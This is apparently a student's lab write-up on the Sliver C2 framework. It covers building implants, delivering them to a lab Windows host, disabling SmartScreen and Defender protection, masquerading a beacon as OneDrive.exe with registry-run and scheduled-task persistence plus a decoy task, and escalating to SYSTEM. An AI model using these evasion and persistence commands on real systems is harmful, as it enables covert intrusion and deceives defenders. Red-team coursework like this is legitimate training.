### Initial Setup

Initial Kali config

![{6A41E9E6-B13D-4622-8C80-873273F9AE18}](https://github.com/user-attachments/assets/3da6b2ff-6162-4026-911d-807dca0c6f62)

![{B1F05965-580C-4402-BB34-53D1A21DAB61}](https://github.com/user-attachments/assets/87a60ace-f0ac-4a2c-b23b-2a2010ab060c)

update with ```sudo apt update```

![{C71B984B-2E6D-4F77-8349-6EB22653DE90}](https://github.com/user-attachments/assets/50ff6c15-6dbe-4aae-ac9b-7e26805fbfdd)

Installing Silver C2 with ```sudo apt install sliver```

![{D651E001-69DC-4577-8932-82EEFCCA541B}](https://github.com/user-attachments/assets/bf5abf19-28f1-470f-bed6-b68759c09c0d)

It can take a while

![{49C9CCB9-1FD7-474E-B840-7856D10C7CD6}](https://github.com/user-attachments/assets/00b7afe8-53de-480e-afca-bfb5d8d350b2)

## Task 1 – Working with Sliver

### 1.1 Starting Sliver

open a new tab, start sliver server with the command ```sliver-server```

![{40EF1275-03CD-420E-A707-C4AEF41BB226}](https://github.com/user-attachments/assets/06801dc9-239a-4a71-a26d-28c39fb30c93)

we enter multiplayer mode with ```multiplayer```

![{0411B93A-5108-49B4-BF36-F646709D874D}](https://github.com/user-attachments/assets/4e08bc48-17a3-43f3-aaed-5e51c1ddfd82)

and we run ```jobs``` to see if the server is ready

If it looks like this, it's ready to go!

![{E023DBC9-6450-4DA3-98EE-403D3617B9B2}](https://github.com/user-attachments/assets/f2fb4038-7282-4c9c-905a-0768ed6e3cb8)

## Deliverable #1.1 - What is the protocol and port number that the server is running on and can we change it to something different?

The server is running using tcp on port 31337. 

The way I found to change port is a bit involved. 

We need to edit ```/home/champuser/.sliver/configs/server.json```

and change this value to the port that you want

![image](https://github.com/user-attachments/assets/07ad5f4b-7e8a-4b34-8835-a6e8a2fc16b3)

Then we must edit the client config file ```/home/champuser/simlab_10.0.5.110.cfg```

Change this value to your desired port

![image](https://github.com/user-attachments/assets/7cdcff01-1508-482c-98eb-4244e16fc9c7)

Reload the config files with ```sliver-client import /home/champuser/simlab_10.0.5.110.cfg```

![image](https://github.com/user-attachments/assets/17c4703f-b3cb-48ea-865f-1df2e945f219)

Then we need to start the server in daemon mode, which is the only way to get it to load server.json. Daemon mode works a bit differently from just normally running the command in that it provides no interactive CLI for the server application, and runs multiplayer integrally on startup rather than as a startable job because the client is the only way to access.

We do this with ```sliver-server daemon```

![image](https://github.com/user-attachments/assets/a4e4edaa-fdbd-43e9-a71f-315f860136f4)

It should hang on this command because it is treating the program like a service

Open a new terminal window and start up the client with ```sliver-client```

![image](https://github.com/user-attachments/assets/2b3df4bf-2230-4ee7-ad60-423b9acbc5ce)

As we can see, it connects on the new port "12345"

I feel like there is probably an easier and more convenient way to do this but I already spent a long time figuring out how to get this to work so I am moving on.

https://sliver.sh/docs?name=Multi-player+Mode

https://github.com/BishopFox/sliver/wiki/Daemon-Mode/62760f052edba557b974923b373b67ef2fa3731f

### 1.2 New Client

We create a new client with ```new-operator -n simlab -l 10.0.5.110``` (don't use this IP, add your own)

![image](https://github.com/user-attachments/assets/d223c850-da6a-46b5-9513-8796640436b2)

In a new terminal tab, import the Sliver client configuration with ```sliver-client import /home/champuser/simlab_....```

![image](https://github.com/user-attachments/assets/18b4022d-cb9d-4e4b-b2bf-86eabd423e67)

You should now be able to connect with ```sliver-client```

![image](https://github.com/user-attachments/assets/fcd8dadc-fdcb-4a61-9d3d-98689b028d53)

Check for active sessions with ```sessions```

![image](https://github.com/user-attachments/assets/f1f93737-7040-4164-97fc-18c91e161c72)

# Task 2 – Creating and Using Implants

## Creating Session Implant

Create profile for session implant with ```profiles new --mtls 10.0.5.110 --format exe --os windows --arch amd64 windows-session```

![image](https://github.com/user-attachments/assets/0890202d-9662-491d-aced-a38a16b3b7e6)

(make sure you use your own IP address in place of this one)

Now we will create the beacon profile with ```profiles new beacon --mtls 10.0.5.110 --format exe --seconds 5 --jitter 3 --os windows --arch amd64 windows-beacon```

![image](https://github.com/user-attachments/assets/382a06fd-cbf7-47d2-bf7f-72ab5cc63ff6)

## Deliverable 2.1 - Submit a screenshot showing the successful creation of the two profiles mentioned above. Your screenshot should show something similar to what is seen in figure 2.1

![image](https://github.com/user-attachments/assets/e3de0ae3-809d-4185-b788-0cb8992c24d1)

### 2.2 Generating Implants & Starting a Web Server

We use two commands to generate a session and beacon implant:

```profiles generate --save ~/Public/imp1.exe windows-session```

and

```profiles generate --save ~/Public/beacon1.exe windows-beacon```

![image](https://github.com/user-attachments/assets/126b3b3b-fe6d-492c-b719-fccc8c6723c7)

Now open a third terminal and navigate to ~/Public with ```cd Public```

![image](https://github.com/user-attachments/assets/a18251af-ca7c-40f8-a086-1530cdf3b04c)

and run the command ```file imp1.exe beacon1.exe```to check for the implants we just created

## Deliverable 2.2# - Submit a screenshot similar to what is seen in figure 2.5 that shows the type of implants you just created.

![image](https://github.com/user-attachments/assets/17f00749-4462-4244-bceb-d67c931f3d8a)

### Webserver startup

Start up the web server with ```sudo python3 -m http.server 80```

![image](https://github.com/user-attachments/assets/bc4f997a-fbfd-4c3a-a7ca-564b80840ad4)

Test connection to server...

![image](https://github.com/user-attachments/assets/5b0bbe3c-431c-4655-8738-52b840718913)

### 2.3 Preparing a Directory for Our Files

Preparing a directory for our files: run ```sudo mkdir /var/www/html/files``` to create it

Copy the two executables from ~/Public to /var/www/html/files using the command ```sudo cp ~/Public/*.exe /var/www/html/files```

![image](https://github.com/user-attachments/assets/dda156e0-f9f3-400e-adde-5964e030486c)

Let's make sure we have the proper permissions on the directory and the files with ```sudo chmod -R 755 /var/www/html/files/```

![image](https://github.com/user-attachments/assets/14c81711-bbfe-4096-8e2f-20c19516be35)

# Task 3 - Interacting with Our Sessions

Back on the client window, see what sessions are available with ```sessions```

No sessions so far

![image](https://github.com/user-attachments/assets/6d0465b6-c490-40e3-9132-73d486d2be8b)

### 3.1 Activating mtls Listener

On the server, activate MTLS listener with ```mtls```

![image](https://github.com/user-attachments/assets/d84d0607-2d78-467b-8580-b5852e474c12)

### 3.2 Downloading and Deploying Our Implants

Now, we will be testing this with the windows workstation **wks1.** Use it to connect to your kali VM

It didn't work because my python webserver was still running out of my Public folder

![image](https://github.com/user-attachments/assets/8b2abb99-4d9f-4364-b2ae-9ce403406f1b)

I needed to re-run it from /var/www/html

![image](https://github.com/user-attachments/assets/bf8b2ef2-a0a5-46a9-87b1-19ea09ac8457)

![image](https://github.com/user-attachments/assets/737936a1-812c-43f5-b94c-3bc7ca20ce95)

It worked!

Download ```imp1.exe```

![image](https://github.com/user-attachments/assets/b241c868-c165-4bc9-8713-af3dc140b4fb)

Your web browser may prevent you from downloading this. 

![image](https://github.com/user-attachments/assets/081da326-3287-4227-ade9-51d32476dc45)

If it doesn't work, try it in Firefox

![image](https://github.com/user-attachments/assets/248a62c8-8bd7-4a7e-9355-f8a503dcc54b)

Then run imp1.exe as administrator

![image](https://github.com/user-attachments/assets/d231ae52-8071-4f1a-90a7-06e10b33ac48)

You may get this warning.

![image](https://github.com/user-attachments/assets/822d8f7c-90a9-48ef-a1d7-563db3d9f914)

If so, you may need to temporarily disable real-time protection

![image](https://github.com/user-attachments/assets/47f82d09-9403-44ea-8698-03b757e528db)

This worked!

![image](https://github.com/user-attachments/assets/19369f6c-378f-44ef-b90c-472d79bf1745)

Back on the kali system, open the client window and enter ```sessions``` once again

![image](https://github.com/user-attachments/assets/c6fea79f-40a4-4a45-b8e2-4dc33c3ae8ad)

This is what we are looking for. The session with wks01 has been established!

To interact with this session, enter ```use [ID]```

![image](https://github.com/user-attachments/assets/e9a86a87-7a8e-4893-b287-e8bf3b72f19c)

It will assign a codename to the session

Try running some commands to see if it can process them as wks01.

## Deliverable 3.1# - Submit proof that you have connected to the victim system, this could be by running the “ifconfig” command or anything or your choice (e.g. whoami, ls, etc).

![image](https://github.com/user-attachments/assets/13bebd55-c7f3-43df-8047-f322d913d5b2)

To avoid any issues moving forward, let's disable this Windows SmartScreen. This can be done from your sliver client using the following command:

```execute -o REG ADD "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer" /v SmartScreenEnabled /t REG_SZ /d "Off"```

![image](https://github.com/user-attachments/assets/2e7c5f42-dd6b-4e70-8e7e-7724871e81f1)

# Task 4 – Persistence & Lateral Movement

### 4.1 Uploading the Beacon Implant

We will upload the beacon implant we created earlier to the wks01 target and disguise it as "onedrive.exe"

We will use this command:

```upload '/var/www/html/files/beacon1.exe' 'C:\Users\Public\OneDrive.exe'```

![image](https://github.com/user-attachments/assets/312d86fb-49a6-4c6b-82c2-6c2f86ed3d4b)

Q&A: Why did we upload the beacon.exe to the C:\Users\Public directory?

### 4.2 Registry - Autorun

We upload beacon.exe to the C:\Users\Public so that it is in a directory that is available to all users, meaning it stays active no matter who is logged in, increasing the persistency of the threat. Changing users will not disable the beacon.

Now we will add autorun for this .exe to the Windows Registry with the following command:

```execute -o reg add "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /V "OneDriveUpdater" /t REG_SZ /F /D "C:\Users\Public\OneDrive.exe"```

![image](https://github.com/user-attachments/assets/5f39dc48-3aa8-49c5-94d3-9fe51e8cafed)

## Deliverable 4.1 - Submit proof that you have both tasks performed successfully.

![image](https://github.com/user-attachments/assets/f3da740b-7d3e-470a-ad69-69d564097757)

We log out and log back in

![image](https://github.com/user-attachments/assets/62d696ef-5437-445b-b70d-e0b7fb77b4ef)

We see that "OneDrive" has been added to the Users/Public Folder

![image](https://github.com/user-attachments/assets/d38e376e-84db-471b-98b3-77d329e7c450)

And we can see that "OneDriveUpdater" has been added to the Windows Registry.

![image](https://github.com/user-attachments/assets/67f1b1ef-fef4-4bd8-9384-0d3026cf2805)

### 4.3 Scheduled Tasks
 
Using Scheduled tasks, We will add another persistence mechanism plus a diversion.

The diversion will be a fake scheduled network task. We will reopen the sliver shell and run:

```execute -o schtasks /Create /F /SC MINUTE /MO 3 /ST 18:00 /TN PingBing /TR "cmd.exe /c ping -c 10 bing.com"```

![image](https://github.com/user-attachments/assets/265d6e07-b235-49de-b81a-973be119ddbf)

Now, we add configuration to run ```imp1.exe```

We upload another copy with: ```upload '/var/www/html/files/imp1.exe' 'C:\Users\Public\Downloads\Checkme.exe'```

![image](https://github.com/user-attachments/assets/d7dd079d-c3d4-47ff-808e-8963f1903227)

and execute it with: ```execute -o schtasks /Create /F /SC MINUTE /MO 3 /ST 18:00 /TN CheckMe /TR C:\Users\Public\Downloads\Checkme.exe```

![image](https://github.com/user-attachments/assets/4179f9c6-e9b5-49b1-8de8-d6346759d852)

## Deliverable 4.2 - Submit proof that you have both tasks performed successfully.

In task scheduler on wks01, we can now see the ```PingBing``` fake network task we scheduled to distract their technicians

![image](https://github.com/user-attachments/assets/6342afa8-cb7b-4ec4-ad03-94b4202d173b)

CheckMe is here too, but it is failing due to an unknown file location. I think its because my command to set it up lacked quote marks around the location. I just fixed it manually here.

![image](https://github.com/user-attachments/assets/792dfbfd-e50a-4161-ae87-e80c0fbe1510)

![image](https://github.com/user-attachments/assets/700ea3b4-4fc0-4613-a8d3-1a4517199e19)

![image](https://github.com/user-attachments/assets/2fa3afff-a4e9-4416-8c71-ec9c91a14f8a)

Seems to be running properly now

### 4.4 Getting SYSTEM

We execute our privileges to SYSTEM with ```getsystem```

![image](https://github.com/user-attachments/assets/a2ab5c7b-0bfd-4080-b230-129d0ae950d7)

NOTE: I needed to unjoin wks01 from the domain and repeat several of the above steps to get this to work!

This should give us access to a new system session, switch to it

![image](https://github.com/user-attachments/assets/bda3b0db-b658-4f86-af92-dd19841ec8a1)

We're in!

## Deliverable 4.3 - Submit proof that you have obtained SYSTEM on your Windows system.

![image](https://github.com/user-attachments/assets/19b28732-c3b1-4ecb-aee7-85f6491f4d2d)

# Reflection

This was probably my favorite lab yet. Until this point, we have been playing defense, learning about different ways to harden systems and respond to threats. This time, we got to play the attacker, and learn how a basis persistent threat operates. We briefly learned about persistent threats from the SolarWinds discussion board assignment during the second week of class, and I was hoping we would get to demo this type of situation. I would have appreciated a bit more guidance on deliverable 1.1, specifically the part about getting sliver-server to run on a different port. It took me a long time to figure out a way to do this, and I feel like there is probably an easier way than the one I found. Also, the third command of part 4.3 did not work properly the first time I did it because the file directory is not in quotations, so it did not include the /'s properly. The one other issue I had was that "getsystem" kept failing, and I think that had to do with the PC still being part of Active Directory. I left the domain, re-did some of the commands that were undone by this, and then it worked. Overall, I thought this was a great lab, and I am looking forward to moving on to the second part.
